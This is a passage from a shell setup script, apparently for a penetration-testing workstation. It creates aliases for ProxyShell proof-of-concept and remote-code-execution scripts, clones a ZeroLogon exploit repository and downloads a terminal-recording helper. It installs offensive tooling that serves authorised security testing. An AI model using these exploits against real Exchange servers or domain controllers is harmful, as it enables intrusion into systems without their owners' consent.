echo "alias proxyshell-poc='$INTERNALS_DIR/proxyshell-poc/bin/python3 $INTERNALS_DIR/proxyshell-poc/proxyshell.py'" >> ~/.zshrc
echo "alias proxyshell-rce='$INTERNALS_DIR/proxyshell-poc/bin/python3 $INTERNALS_DIR/proxyshell-poc/proxyshell_rce.py'" >> ~/.zshrc

# ZeroLogon
cd $INTERNALS_DIR
git clone https://github.com/dirkjanm/CVE-2020-1472.git Zerologon

#############################################################
### Installation of utils scripts
#############################################################

# Record your terminal activity
cd $HOME
wget https://raw.githubusercontent.com/afkfr0mkeyb0ard/LinuxScripts/refs/heads/main/record.sh
chmod +x record.sh

echo "alias record='$HOME/record.sh'" >> ~/.zshrc
